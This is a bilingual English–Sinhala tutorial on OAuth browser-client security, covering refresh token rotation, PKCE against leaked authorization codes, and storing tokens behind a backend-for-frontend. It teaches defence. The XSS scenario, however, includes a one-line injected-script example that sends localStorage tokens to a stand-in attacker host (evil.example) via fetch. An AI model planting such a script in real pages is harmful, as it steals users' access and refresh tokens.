_Words to know:_ Backend for Frontend (OAuth), Token-mediating backend, HttpOnly cookie · _Message:_ Set-Cookie: an HttpOnly session cookie

---

### 8. Expiry and refresh · Expire වෙන එකයි refresh කරන එකයි

**Watch:** Ten minutes later the access token has expired: the Orders API answers 401 (“401 · invalid_token (expired)”). The BFF sends its refresh token to Shop Accounts and gets a new access token and a new refresh token; the old one is now used up (“rt_1 used up → rt_2 issued”). The retry succeeds. Shop Accounts shows the limit (“refresh ends at 8 h, no later”).

**බලන්න:** විනාඩි දහයකට පස්සේ access token එක expire වෙලා: Orders API එක 401 කියනවා (“401 · invalid_token (expire)”). BFF එක refresh token එක Shop Accounts ට යවලා අලුත් access token එකකුයි අලුත් refresh token එකකුයි ගන්නවා; පරණ එක දැන් ඉවරයි (“rt_1 ඉවරයි → rt_2 ආවා”). ආයෙත් කරපු call එක සාර්ථකයි. Shop Accounts සීමාව පෙන්නනවා (“refresh පැය 8 න් ඉවරයි”).

#### Beginner

**In simple words**

The pass only works for a short time, so a stolen one isn’t worth much. When it runs out, the guard uses the second ticket to get a new pass, and gets a new ticket too, because each ticket only works once. After a whole day, even the tickets stop, and you’ll be asked again.

**Like in real life**

A day ticket at the pool: you can go in and out with a new stamp each time, but it ends at closing time.

**සරලව කිව්වොත්**

Pass එක වැඩ කරන්නේ ටික වෙලාවකට විතරයි, ඒ නිසා හොරකම් කරපු එකකින් ලොකු වැඩක් නැහැ. ඒක ඉවර වුණාම, මුරකාරයා දෙවෙනි ticket එකෙන් අලුත් pass එකක් ගන්නවා, අලුත් ticket එකකුත් ගන්නවා, මොකද හැම ticket එකක්ම වැඩ කරන්නේ එක පාරයි. මුළු දවසකට පස්සේ, tickets පවා නවතිනවා, ඔයාගෙන් ආයෙත් අහනවා.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

Pool එකේ දවසේ ticket එකක් වගේ: හැම පාරම අලුත් stamp එකක් එක්ක ඇතුළට එළියට යන්න පුළුවන්, හැබැයි වහන වෙලාවට ඒක ඉවරයි.

#### Advanced

**How it works**

- **Refreshing (RFC 6749 §6)::** grant_type=refresh_token at the token endpoint. The BFF is a confidential client, so it also authenticates itself (RFC 10017 §6.1.2.2).
- **Public clients need more,:** because their refresh tokens are bearer tokens a script could steal. The authorization server (RFC 9700 §2.2.2, RFC 10017 §6.3.2.3) MUST rotate refresh tokens on each use or sender-constrain them; with rotation, if both the attacker and the app use the same token, the server sees the reuse and revokes the whole chain (RFC 9700 §4.14.2).
- **A maximum lifetime::** the server MUST set one (or an idle expiry), and MUST NOT let rotation stretch it. With 10-minute access tokens and an 8-hour refresh token, the second refresh token lasts 7 h 50 min, and after 8 hours the user logs in again.
- **What’s gone::** the implicit grant (tokens straight in the redirect URL) SHOULD NOT be used and the password grant MUST NOT be (RFC 9700 §2.1.2, §2.4); OAuth 2.1 omits both and makes PKCE the default (§10).

**Example**

_A refresh, with rotation_

```http
POST /token HTTP/1.1
Host: accounts.shop.example
Authorization: Basic cHJpY2UtdHJhY2tlci1iZmY6…
Content-Type: application/x-www-form-urlencoded

grant_type=refresh_token&refresh_token=rt_1…

HTTP/1.1 200 OK
Cache-Control: no-store

{"access_token": "at_Zp2…", "token_type": "Bearer", "expires_in": 600,
 "refresh_token": "rt_2…"}
```

**මෙය වැඩ කරන හැටි**

- **Refresh කරන එක (RFC 6749 §6)::** token endpoint එකේ grant_type=refresh_token. BFF එක confidential client එකක්, ඒ නිසා ඒක තමන්වත් authenticate කරනවා (RFC 10017 §6.1.2.2).
- **Public clients ට තව දේවල් ඕනේ,:** මොකද ඒවායේ refresh tokens script එකකට හොරකම් කරන්න පුළුවන් bearer tokens. Authorization server එක (RFC 9700 §2.2.2, RFC 10017 §6.3.2.3) හැම පාවිච්චියකදීම refresh tokens rotate කරන්න, නැත්නම් sender-constrain කරන්න ඕනේ (MUST); rotation එක්ක, attacker සහ app එක දෙන්නම එකම token එක පාවිච්චි කළොත්, server එක ඒ නැවත පාවිච්චිය දැකලා මුළු chain එකම revoke කරනවා (RFC 9700 §4.14.2).
- **උපරිම ආයු කාලයක්::** server එක එකක් set කරන්නම ඕනේ (MUST) (නැත්නම් idle expiry එකක්), rotation එකට ඒක දික් කරන්න දෙන්න බැහැ (MUST NOT). විනාඩි 10 access tokens සහ පැය 8 refresh token එකක් එක්ක, දෙවෙනි refresh token එක පැය 7 විනාඩි 50 යි, පැය 8 කට පස්සේ user ආයෙත් login වෙනවා.
- **නැති වුණ දේවල්::** implicit grant එක (tokens කෙලින්ම redirect URL එකේ) පාවිච්චි කරන්න හොඳ නැහැ (SHOULD NOT), password grant එක පාවිච්චි කරන්නම බැහැ (MUST NOT) (RFC 9700 §2.1.2, §2.4); OAuth 2.1 දෙකම අයින් කරලා PKCE default කරනවා (§10).

**උදාහරණය**

_Rotation එක්ක refresh එකක්_

```http
POST /token HTTP/1.1
Host: accounts.shop.example
Authorization: Basic cHJpY2UtdHJhY2tlci1iZmY6…
Content-Type: application/x-www-form-urlencoded

grant_type=refresh_token&refresh_token=rt_1…

HTTP/1.1 200 OK
Cache-Control: no-store

{"access_token": "at_Zp2…", "token_type": "Bearer", "expires_in": 600,
 "refresh_token": "rt_2…"}
```

_Words to know:_ Token expiry, Refresh token rotation, Implicit grant, Password grant · _Message:_ A new access token and a new refresh token

---

## Scenarios

## Scenario: A stolen authorization code · හොරකම් කරපු authorization code එකක්

The code from the redirect leaks to an attacker, who tries to swap it for tokens without the code_verifier. Shop Accounts refuses.

Redirect එකේ code එක attacker කෙනෙක්ට leak වෙනවා. එයා code_verifier එක නැතුව ඒක tokens වලට මාරු කරන්න හදනවා. Shop Accounts ප්‍රතික්ෂේප කරනවා.

### 1. Redeemed without the verifier · Verifier එක නැතුව redeem කරනවා

**Watch:** The code from step 4 leaks: it’s in a URL, so browser history, a log or a Referer header can expose it (“code leaked”). The attacker’s server sends it to POST /token with Price Tracker’s public client_id, but without the code_verifier, which never left the page. Shop Accounts refuses (“no code_verifier · invalid_grant”).

**බලන්න:** පියවර 4 එකේ code එක leak වෙනවා: ඒක URL එකක තියෙන නිසා browser history, log එකක් නැත්නම් Referer header එකකින් ඒක එළියට යන්න පුළුවන් (“code එක leak වුණා”). Attacker ගේ server එක Price Tracker ගේ public client_id එකත් එක්ක ඒක POST /token එකට යවනවා, හැබැයි page එකෙන් කවදාවත් එළියට නොගිය code_verifier එක නැතුව. Shop Accounts ප්‍රතික්ෂේප කරනවා (“verifier නැහැ · invalid_grant”).

#### Beginner

**In simple words**

Someone picks up the claim ticket and tries to collect the pass. The desk asks for the secret word. They don’t know it, so they get nothing.

**Like in real life**

Finding someone’s parcel-locker number is no use without the PIN.

**සරලව කිව්වොත්**

කවුරුහරි claim ticket එක අහුලගෙන pass එක ගන්න හදනවා. Desk එක රහස් වචනය අහනවා. එයා ඒක දන්නේ නැහැ, ඒ නිසා එයාට මුකුත් ලැබෙන්නේ නැහැ.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

කෙනෙක්ගේ parcel-locker number එක හම්බවුණාට PIN එක නැතුව වැඩක් නැහැ.

#### Advanced

**How it works**

- **A public client has no secret,:** so without PKCE a leaked code is enough to get tokens (RFC 9700 §4.5).
- **The challenge from step 2:** binds the code to whoever holds the verifier; the server MUST require it (RFC 9700 §2.1.1) and answers 400 with invalid_grant (RFC 7636 §4.6, RFC 6749 §5.2).
- **How codes leak::** RFC 9700 §4.2–4.3 lists Referer headers and browser history.

**Example**

_The attacker’s token request_

```http
POST /token HTTP/1.1
Host: accounts.shop.example
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=SplxlOBeZQQYbYS6WxSbIA&client_id=price-tracker
(no code_verifier)

HTTP/1.1 400 Bad Request
{"error": "invalid_grant"}
```

**මෙය වැඩ කරන හැටි**

- **Public client එකකට secret එකක් නැහැ,:** ඒ නිසා PKCE නැතුව leak වුණ code එකක් tokens ගන්න ඇති (RFC 9700 §4.5).
- **පියවර 2 එකේ challenge එක:** code එක verifier එක තියෙන කෙනාට බඳිනවා; server එක ඒක ඉල්ලන්නම ඕනේ (MUST) (RFC 9700 §2.1.1), invalid_grant එක්ක 400 කියලා උත්තර දෙනවා (RFC 7636 §4.6, RFC 6749 §5.2).
- **Codes leak වෙන විදිහ::** RFC 9700 §4.2–4.3 Referer headers සහ browser history ගැන කියනවා.

**උදාහරණය**

_Attacker ගේ token request එක_

```http
POST /token HTTP/1.1
Host: accounts.shop.example
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=SplxlOBeZQQYbYS6WxSbIA&client_id=price-tracker
(no code_verifier)

HTTP/1.1 400 Bad Request
{"error": "invalid_grant"}
```

_Words to know:_ Authorization code, PKCE · _Message:_ 400: invalid_grant

---

## Scenario: Token in localStorage meets XSS · localStorage එකේ token එකට XSS හම්බවෙනවා

A browser-only version keeps its tokens in localStorage. An injected script sends them to the attacker, who calls the Orders API with them.

Browser එකේ විතරක් run වෙන version එකක් tokens localStorage එකේ තියනවා. Inject කරපු script එකක් ඒවා attacker ට යවනවා, එයා ඒවායින් Orders API එකට call කරනවා.

### 1. The token leaves the browser · Token එක browser එකෙන් එළියට යනවා

**Watch:** A browser-based version of Price Tracker keeps its tokens in localStorage. An injected script runs in the page (“script read localStorage”) and sends the access and refresh tokens to the attacker’s server, which calls the Orders API with them and gets your orders (“stolen token · 200 OK”). The API can’t tell it isn’t Price Tracker.

**බලන්න:** Price Tracker ගේ browser-based version එකක් tokens localStorage එකේ තියනවා. Inject කරපු script එකක් page එකේ run වෙනවා (“script එක localStorage කියෙව්වා”), access සහ refresh tokens attacker ගේ server එකට යවනවා, ඒක ඒවායින් Orders API එකට call කරලා ඔයාගේ orders ගන්නවා (“හොර token · 200 OK”). ඒ Price Tracker නෙවෙයි කියලා API එකට කියන්න බැහැ.

#### Beginner

**In simple words**

The pass was in the page’s pocket, and a pickpocket got into the page. Now the thief uses the pass from their own home, and keeps renewing it with the ticket.

**Like in real life**

Leaving your house key under the doormat: anyone who looks there can copy it.

**සරලව කිව්වොත්**

Pass එක තිබ්බේ page එකේ සාක්කුවේ, pickpocket කෙනෙක් page එකට ඇතුළු වුණා. දැන් හොරා pass එක තමන්ගේම ගෙදර ඉඳන් පාවිච්චි කරනවා, ticket එකෙන් ඒක දිගටම අලුත් කරනවා.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

ගෙදර යතුර පාපිස්නාව යට තියනවා වගේ: එතන බලන ඕනම කෙනෙක්ට ඒක copy කරන්න පුළුවන්.

#### Advanced

**How it works**

- **Injected script has the same rights as the app’s own code,:** and localStorage is readable by any script on the origin (RFC 10017 §5, §8.5).
- **A stolen refresh token:** keeps working until it expires or the server spots reuse (§5.2.1).
- **With the BFF:** there’s no token in the browser to take. The script can still call the BFF through the page while it’s open (§5.1.4), so preventing XSS (output encoding, CSP) still matters.

**Example**

_Stored, then stolen_

```
// The app
localStorage.setItem("tokens", JSON.stringify(tokens));

// An injected script: same origin, same rights
fetch("https://evil.example/c", { method: "POST", body: localStorage.getItem("tokens") });
```

**මෙය වැඩ කරන හැටි**

- **Inject කරපු script එකකට app එකේම code එකට තියෙන අයිතිම තියෙනවා,:** origin එකේ ඕනම script එකකට localStorage කියවන්න පුළුවන් (RFC 10017 §5, §8.5).
- **හොරකම් කරපු refresh token එකක්:** expire වෙනකම්, නැත්නම් server එක නැවත පාවිච්චිය අල්ලගන්නකම් වැඩ කරනවා (§5.2.1).
- **BFF එක එක්ක:** browser එකේ ගන්න token එකක් නැහැ. Page එක open කරලා තියෙද්දී script එකට page එක හරහා BFF එකට call කරන්න තාමත් පුළුවන් (§5.1.4), ඒ නිසා XSS වළක්වන එක (output encoding, CSP) තාමත් වැදගත්.

**උදාහරණය**

_තියලා, ඊට පස්සේ හොරකම් කරලා_

```
// The app
localStorage.setItem("tokens", JSON.stringify(tokens));

// An injected script: same origin, same rights
fetch("https://evil.example/c", { method: "POST", body: localStorage.getItem("tokens") });
```

_Words to know:_ Bearer token, Backend for Frontend (OAuth) · _Message:_ The tokens, sent to the attacker

---

## Parts of the scene

### Price Tracker page (browser)

|                   | English                                                                                                                                                                                                                                       | සිංහල                                                                                                                                                                                                                                                   |
| ----------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Kind              | OAuth client (in the browser)                                                                                                                                                                                                                 | OAuth client (browser එකේ)                                                                                                                                                                                                                             |
| Simple summary    | The Price Tracker app, open in your browser.                                                                                                                                                                                                  | ඔයාගේ browser එකේ open කරලා තියෙන Price Tracker app එක.                                                                                                                                                                                                 |
| Like in real life | Like a helper who wants to look at your shopping receipts.                                                                                                                                                                                    | ඔයාගේ shopping receipts බලන්න කැමති උදව්කාරයෙක් වගේ.                                                                                                                                                                                                       |
| What it does      | Asks the shop for permission; Shows you when prices drop                                                                                                                                                                                      | කඩෙන් අවසර ඉල්ලනවා; මිල අඩු වුණාම ඔයාට කියනවා                                                                                                                                                                                                                |
| Talks to          | Shop Accounts; Orders API; Price Tracker BFF                                                                                                                                                                                                  | Shop Accounts; Orders API; Price Tracker BFF                                                                                                                                                                                                           |
| Technical summary | A browser app. In chapter 2 it’s the OAuth client itself (a public client); in chapter 3 it’s the front end of a BFF and holds only a session cookie.                                                                                         | Browser app එකක්. 2 වෙනි පරිච්ඡේදයේ ඒකම OAuth client එක (public client එකක්); 3 වෙනි පරිච්ඡේදයේ ඒක BFF එකක front end එක, ඒක ළඟ තියෙන්නේ session cookie එකක් විතරයි.                                                                                                 |
| How it works      | As a browser-based client it makes the PKCE verifier and state, sends the tab to /authorize, checks state on the way back, swaps the code at /token and calls the API with a Bearer token. With a BFF it calls the BFF with a cookie instead. | Browser-based client එකක් විදිහට ඒක PKCE verifier එකයි state එකයි හදනවා, tab එක /authorize එකට යවනවා, ආපහු එද්දී state check කරනවා, /token එකේ code එක මාරු කරනවා, Bearer token එකකින් API එකට call කරනවා. BFF එකක් එක්ක නම් ඒ වෙනුවට cookie එකකින් BFF එකට call කරනවා. |
| Responsibilities  | Start the authorization request; Check state; Keep the code_verifier until the token request; Call the API (directly, or through the BFF)                                                                                                     | Authorization request එක පටන් ගන්නවා; state check කරනවා; Token request එකට වෙනකම් code_verifier එක තියාගන්නවා; API එකට call කරනවා (කෙලින්ම, නැත්නම් BFF එක හරහා)                                                                                                |
| Inputs            | The authorization code; Tokens, or only a session cookie with a BFF                                                                                                                                                                           | Authorization code එක; Tokens, නැත්නම් BFF එකක් එක්ක session cookie එකක් විතරයි                                                                                                                                                                               |
| Outputs           | Authorization and token requests; API calls                                                                                                                                                                                                   | Authorization සහ token requests; API calls                                                                                                                                                                                                             |
| Examples          | verifier kept · challenge sent; state matches ✓; only an HttpOnly cookie                                                                                                                                                                      | verifier තියාගත්තා · challenge යැව්වා; state ගැළපෙනවා ✓; HttpOnly cookie එකක් විතරයි                                                                                                                                                                         |
| Advantages        | Never sees your shop password; Gets only the access it asked for                                                                                                                                                                              | ඔයාගේ කඩේ password එක කවදාවත් දකින්නේ නැහැ; ඉල්ලපු access එක විතරයි ලැබෙන්නේ                                                                                                                                                                                   |
| Limitations       | Can’t keep a secret: it’s a public client; Anything it stores can be read by injected script                                                                                                                                                  | Secret එකක් තියාගන්න බැහැ: ඒක public client එකක්; ඒක තියාගන්න ඕනම දෙයක් inject කරපු script එකකට කියවන්න පුළුවන්                                                                                                                                                     |
| Technologies      | Any modern browser, oidc-client-ts (browser-based clients)                                                                                                                                                                                    |                                                                                                                                                                                                                                                        |

### Shop Accounts (accounts)

|                   | English                                                                                                                                                                                                                                                                                   | සිංහල                                                                                                                                                                                                                                                                                      |
| ----------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Kind              | Authorization server                                                                                                                                                                                                                                                                      | Authorization server                                                                                                                                                                                                                                                                      |
| Simple summary    | The shop’s front desk, where you show who you are and give permission.                                                                                                                                                                                                                    | ඔයා කවුද කියලා පෙන්නලා අවසර දෙන, කඩේ front desk එක.                                                                                                                                                                                                                                          |
| Like in real life | Like a hotel reception that hands out room cards.                                                                                                                                                                                                                                         | Room cards දෙන hotel reception එකක් වගේ.                                                                                                                                                                                                                                                   |
| What it does      | Checks who you are; Asks if you allow it; Hands out passes                                                                                                                                                                                                                                | ඔයා කවුද කියලා check කරනවා; ඔයා ඉඩ දෙනවද කියලා අහනවා; Passes දෙනවා                                                                                                                                                                                                                           |
| Talks to          | Price Tracker page; Price Tracker BFF                                                                                                                                                                                                                                                     | Price Tracker page; Price Tracker BFF                                                                                                                                                                                                                                                     |
| Technical summary | The authorization server: the authorization and token endpoints, login, consent, PKCE checks, token issuing and refresh token rotation.                                                                                                                                                   | Authorization server එක: authorization සහ token endpoints, login, consent, PKCE checks, tokens දෙන එක සහ refresh token rotation.                                                                                                                                                          |
| How it works      | At /authorize it matches the redirect_uri exactly, stores the code_challenge, logs you in, asks for consent and redirects back with a short-lived code. At /token it hashes the code_verifier, compares it with the challenge and issues tokens; on refresh it rotates the refresh token. | /authorize එකේදී ඒක redirect_uri එක හරියටම match කරනවා, code_challenge එක තියාගන්නවා, ඔයාව login කරලා consent අහලා, කෙටි කාලෙකට වලංගු code එකක් එක්ක ආපහු redirect කරනවා. /token එකේදී code_verifier එක hash කරලා challenge එකත් එක්ක සසඳලා tokens දෙනවා; refresh කරද්දී refresh token එක rotate කරනවා. |
| Responsibilities  | Authenticate the resource owner; Ask for consent; Check redirect URIs and PKCE; Issue, rotate and revoke tokens                                                                                                                                                                           | Resource owner ව authenticate කරනවා; Consent අහනවා; Redirect URIs සහ PKCE check කරනවා; Tokens දෙනවා, rotate කරනවා, revoke කරනවා                                                                                                                                                           |
| Inputs            | Authorization requests; Token and refresh requests                                                                                                                                                                                                                                        | Authorization requests; Token සහ refresh requests                                                                                                                                                                                                                                         |
| Outputs           | Authorization codes; Access and refresh tokens; Errors such as invalid_grant                                                                                                                                                                                                              | Authorization codes; Access සහ refresh tokens; invalid_grant වගේ errors                                                                                                                                                                                                                   |
| Examples          | redirect_uri exact match ✓; SHA-256(verifier) = challenge ✓                                                                                                                                                                                                                               | redirect_uri හරියටම ගැළපෙනවා ✓; SHA-256(verifier) = challenge ✓                                                                                                                                                                                                                            |
| Advantages        | One place for login, MFA and consent; Tokens can be scoped and revoked                                                                                                                                                                                                                    | Login, MFA සහ consent එකම තැනක; Tokens වලට scope දාලා revoke කරන්න පුළුවන්                                                                                                                                                                                                                    |
| Limitations       | Every login depends on it; A misconfiguration affects every app                                                                                                                                                                                                                           | හැම login එකක්ම ඒක මත රඳා පවතිනවා; වැරදි configuration එකක් හැම app එකකටම බලපානවා                                                                                                                                                                                                             |
| Technologies      | Keycloak, Auth0, Okta, Microsoft Entra ID, Amazon Cognito, Spring Authorization Server, Duende IdentityServer                                                                                                                                                                             |                                                                                                                                                                                                                                                                                           |

### Price Tracker BFF (bff)

|                   | English                                                                                                                                                                                                                                                                       | සිංහල                                                                                                                                                                                                                                                            |
| ----------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Kind              | Backend for frontend                                                                                                                                                                                                                                                          | Backend for frontend                                                                                                                                                                                                                                            |
| Simple summary    | Price Tracker’s own guard, who keeps the pass safe at home.                                                                                                                                                                                                                   | Pass එක ගෙදර ආරක්ෂිතව තියාගන්න, Price Tracker ගේම මුරකාරයා.                                                                                                                                                                                                          |
| Like in real life | Like a hotel safe that keeps your passport while you carry a room card.                                                                                                                                                                                                       | ඔයා room card එක අරන් යද්දී passport එක තියාගන්න hotel safe එකක් වගේ.                                                                                                                                                                                                 |
| What it does      | Keeps the pass; Shows it for the page when asked                                                                                                                                                                                                                              | Pass එක තියාගන්නවා; Page එක ඉල්ලුවාම ඒ වෙනුවෙන් pass එක පෙන්නනවා                                                                                                                                                                                                       |
| Talks to          | Price Tracker page; Shop Accounts; Orders API                                                                                                                                                                                                                                 | Price Tracker page; Shop Accounts; Orders API                                                                                                                                                                                                                   |
| Technical summary | A confidential OAuth client on the app’s own domain: runs the code flow, keeps the tokens in a session, sets an HttpOnly cookie and forwards API calls with the access token.                                                                                                 | App එකේම domain එකේ තියෙන confidential OAuth client එකක්: code flow එක run කරනවා, tokens session එකක තියාගන්නවා, HttpOnly cookie එකක් set කරනවා, access token එක එක්ක API calls forward කරනවා.                                                                        |
| How it works      | It swaps the code at /token with its client secret and PKCE, stores the tokens with the session, and answers with a __Host-Http- cookie (Secure, HttpOnly, SameSite=Strict). For each API call it finds the session, adds the access token, and refreshes it when it expires. | ඒක client secret එකයි PKCE එකයි එක්ක /token එකේ code එක මාරු කරනවා, tokens session එකත් එක්ක තියාගන්නවා, __Host-Http- cookie එකකින් (Secure, HttpOnly, SameSite=Strict) උත්තර දෙනවා. හැම API call එකකටම session එක හොයලා, access token එක දාලා, expire වුණාම refresh කරනවා. |
| Responsibilities  | Act as a confidential client; Keep tokens out of the browser; Forward API calls with the access token; Refresh tokens                                                                                                                                                         | Confidential client එකක් විදිහට වැඩ කරනවා; Tokens browser එකෙන් එළියේ තියනවා; Access token එක එක්ක API calls forward කරනවා; Tokens refresh කරනවා                                                                                                                       |
| Inputs            | Calls from the page, with the session cookie                                                                                                                                                                                                                                  | Session cookie එක එක්ක page එකෙන් එන calls                                                                                                                                                                                                                        |
| Outputs           | API calls with the access token; A session cookie                                                                                                                                                                                                                             | Access token එක එක්ක API calls; Session cookie එකක්                                                                                                                                                                                                               |
| Examples          | tokens kept here                                                                                                                                                                                                                                                              | tokens මෙතන තියාගන්නවා                                                                                                                                                                                                                                            |
| Advantages        | No token in the browser to steal; Can authenticate itself to Shop Accounts                                                                                                                                                                                                    | Browser එකේ හොරකම් කරන්න token එකක් නැහැ; Shop Accounts ට තමන්ව authenticate කරන්න පුළුවන්                                                                                                                                                                              |
| Limitations       | One more server to run; Injected script can still call it through the open page                                                                                                                                                                                               | Run කරන්න තව server එකක්; Inject කරපු script එකකට open page එක හරහා ඒකට call කරන්න තාමත් පුළුවන්                                                                                                                                                                        |
| Technologies      | A small server (Node, .NET, Java), Duende.BFF, Auth.js / NextAuth                                                                                                                                                                                                             |                                                                                                                                                                                                                                                                 |

### Orders API (api)

|                   | English                                                                                                                                                                                                                          | සිංහල                                                                                                                                                                                                                         |
| ----------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Kind              | Resource server                                                                                                                                                                                                                  | Resource server                                                                                                                                                                                                              |
| Simple summary    | The counter that has your order list and checks the pass.                                                                                                                                                                        | ඔයාගේ order list එක තියෙන, pass එක check කරන counter එක.                                                                                                                                                                      |
| Like in real life | Like a guard at a festival who checks wristbands.                                                                                                                                                                                | Festival එකක wristbands check කරන මුරකාරයෙක් වගේ.                                                                                                                                                                              |
| What it does      | Checks the pass; Hands out your orders                                                                                                                                                                                           | Pass එක check කරනවා; ඔයාගේ orders දෙනවා                                                                                                                                                                                      |
| Talks to          | Price Tracker page; Price Tracker BFF                                                                                                                                                                                            | Price Tracker page; Price Tracker BFF                                                                                                                                                                                        |
| Technical summary | The resource server: validates the access token (expiry, audience, scope) on every request.                                                                                                                                      | Resource server එක: හැම request එකකදීම access token එක validate කරනවා (expiry, audience, scope).                                                                                                                              |
| How it works      | It reads the Bearer token from the Authorization header and checks it by introspection or by verifying a signed token. It answers 401 invalid_token for an expired or bad token and 403 insufficient_scope for too little scope. | ඒක Authorization header එකෙන් Bearer token එක කියවලා, introspection එකකින් නැත්නම් signed token එකක් verify කරලා check කරනවා. Expire වුණ නැත්නම් නරක token එකකට 401 invalid_token, scope මදි නම් 403 insufficient_scope කියලා උත්තර දෙනවා. |
| Responsibilities  | Validate every access token; Refuse tokens meant for another API; Enforce the scope                                                                                                                                              | හැම access token එකක්ම validate කරනවා; වෙන API එකකට හදපු tokens ප්‍රතික්ෂේප කරනවා; Scope එක බලාත්මක කරනවා                                                                                                                          |
| Inputs            | Requests with a Bearer token                                                                                                                                                                                                     | Bearer token එකක් එක්ක requests                                                                                                                                                                                                |
| Outputs           | Orders; 401 or 403 errors                                                                                                                                                                                                        | Orders; 401 නැත්නම් 403 errors                                                                                                                                                                                                 |
| Examples          | orders:read · audience ✓; 401 · invalid_token (expired)                                                                                                                                                                          | orders:read · audience ✓; 401 · invalid_token (expire)                                                                                                                                                                       |
| Advantages        | Never sees passwords; Each call carries its own permission                                                                                                                                                                       | Passwords කවදාවත් දකින්නේ නැහැ; හැම call එකක්ම ඒකේම අවසරය අරන් එනවා                                                                                                                                                               |
| Limitations       | Can’t tell a stolen bearer token from the real client’s                                                                                                                                                                          | හොරකම් කරපු bearer token එකක් ඇත්ත client ගේ එකෙන් වෙන් කරලා අඳුනගන්න බැහැ                                                                                                                                                           |
| Technologies      | Any HTTP API, Token-validation middleware (introspection or JWT)                                                                                                                                                                 |                                                                                                                                                                                                                              |

### Attacker’s server (attacker)

|                   | English                                                                                                                                      | සිංහල                                                                                                                                                              |
| ----------------- | -------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Kind              | Attacker                                                                                                                                     | Attacker                                                                                                                                                          |
| Simple summary    | A thief’s hideout, where stolen tickets and passes are sent.                                                                                 | හොරකම් කරපු tickets සහ passes යවන, හොරෙක්ගේ සැඟවුණු තැන.                                                                                                               |
| Like in real life | Like a pickpocket’s den.                                                                                                                     | Pickpocket කෙනෙක්ගේ ගුහාවක් වගේ.                                                                                                                                     |
| What it does      | Tries to use what was stolen                                                                                                                 | හොරකම් කරපු දේ පාවිච්චි කරන්න හදනවා                                                                                                                                     |
| Talks to          | Shop Accounts; Orders API                                                                                                                    | Shop Accounts; Orders API                                                                                                                                         |
| Technical summary | The attacker’s own machine, which tries to redeem a leaked code or replay stolen tokens from outside your browser.                           | Leak වුණ code එකක් redeem කරන්න, නැත්නම් හොරකම් කරපු tokens ඔයාගේ browser එකෙන් පිටින් replay කරන්න හදන attacker ගේම machine එක.                                              |
| How it works      | It receives whatever leaks or injected script sends it, then calls Shop Accounts or the Orders API directly, pretending to be Price Tracker. | Leak වෙන ඕනම දෙයක්, නැත්නම් inject කරපු script එකක් යවන ඕනම දෙයක් ඒකට ලැබෙනවා, ඊට පස්සේ Price Tracker කියලා රඟපාලා Shop Accounts ට නැත්නම් Orders API එකට කෙලින්ම call කරනවා. |
| Responsibilities  | Redeem leaked codes; Replay stolen tokens                                                                                                    | Leak වුණ codes redeem කරනවා; හොරකම් කරපු tokens replay කරනවා                                                                                                         |
| Inputs            | Leaked codes; Stolen tokens                                                                                                                  | Leak වුණ codes; හොරකම් කරපු tokens                                                                                                                                   |
| Outputs           | Token requests; API calls                                                                                                                    | Token requests; API calls                                                                                                                                         |
| Examples          | code leaked; stolen token · 200 OK                                                                                                           | code එක leak වුණා; හොර token · 200 OK                                                                                                                              |
| Advantages        | None: it’s here to show what the defences stop                                                                                               | කිසිවක් නැහැ: ආරක්ෂාවන් නවත්තන දේ පෙන්නන්නයි මෙතන ඉන්නේ                                                                                                                     |
| Limitations       | Without the code_verifier, a leaked code is useless                                                                                          | code_verifier එක නැතුව, leak වුණ code එකක් වැඩක් නැහැ                                                                                                                 |
| Technologies      | Anything that can send HTTP requests                                                                                                         |                                                                                                                                                                   |

## Words to know

| Term                         | English                                                                                                         | සිංහල                                                                                                              |
| ---------------------------- | --------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------- |
| OAuth 2.0                    | A standard that lets an app get limited access to your data on another service, without your password.          | ඔයාගේ password එක නැතුව, වෙන service එකක තියෙන ඔයාගේ data වලට app එකකට සීමිත access දෙන standard එකක්.                 |
| Resource owner               | Whoever the data belongs to and can allow access to it: here, you.                                              | Data අයිති, ඒවාට access දෙන්න පුළුවන් කෙනා: මෙතන, ඔයා.                                                                  |
| Client                       | The app that wants access on your behalf: here, Price Tracker.                                                  | ඔයා වෙනුවෙන් access ඉල්ලන app එක: මෙතන, Price Tracker.                                                               |
| Authorization server         | The server that logs you in, asks for consent and issues tokens.                                                | ඔයාව login කරලා, consent අහලා, tokens දෙන server එක.                                                              |
| Resource server              | The API that holds the data and accepts access tokens.                                                          | Data තියෙන, access tokens පිළිගන්න API එක.                                                                            |
| Scope                        | A name for what a token allows, such as orders:read.                                                            | Token එකක් ඉඩ දෙන දේට නමක්, orders:read වගේ.                                                                        |
| Authorization code flow      | OAuth’s main flow: a redirect returns a short-lived code, which the client swaps for tokens.                    | OAuth වල ප්‍රධාන flow එක: redirect එකකින් කෙටි කාලෙකට වලංගු code එකක් එනවා, client එක ඒක tokens වලට මාරු කරනවා.          |
| PKCE                         | Proof Key for Code Exchange: the client proves at /token that it started the flow, with a secret only it knows. | Proof Key for Code Exchange: flow එක පටන් ගත්තේ තමන් කියලා, තමන් විතරක් දන්න secret එකකින් client එක /token එකේදී ඔප්පු කරනවා. |
| Code verifier                | A random secret of 43–128 characters that the client keeps until the token request.                             | Token request එකට වෙනකම් client එක තියාගන්න, අකුරු 43–128 ක random secret එකක්.                                         |
| Code challenge               | The SHA-256 hash of the code verifier, base64url-encoded, sent at the start.                                    | Code verifier එකේ SHA-256 hash එක, base64url කරලා, මුලින්ම යවනවා.                                                    |
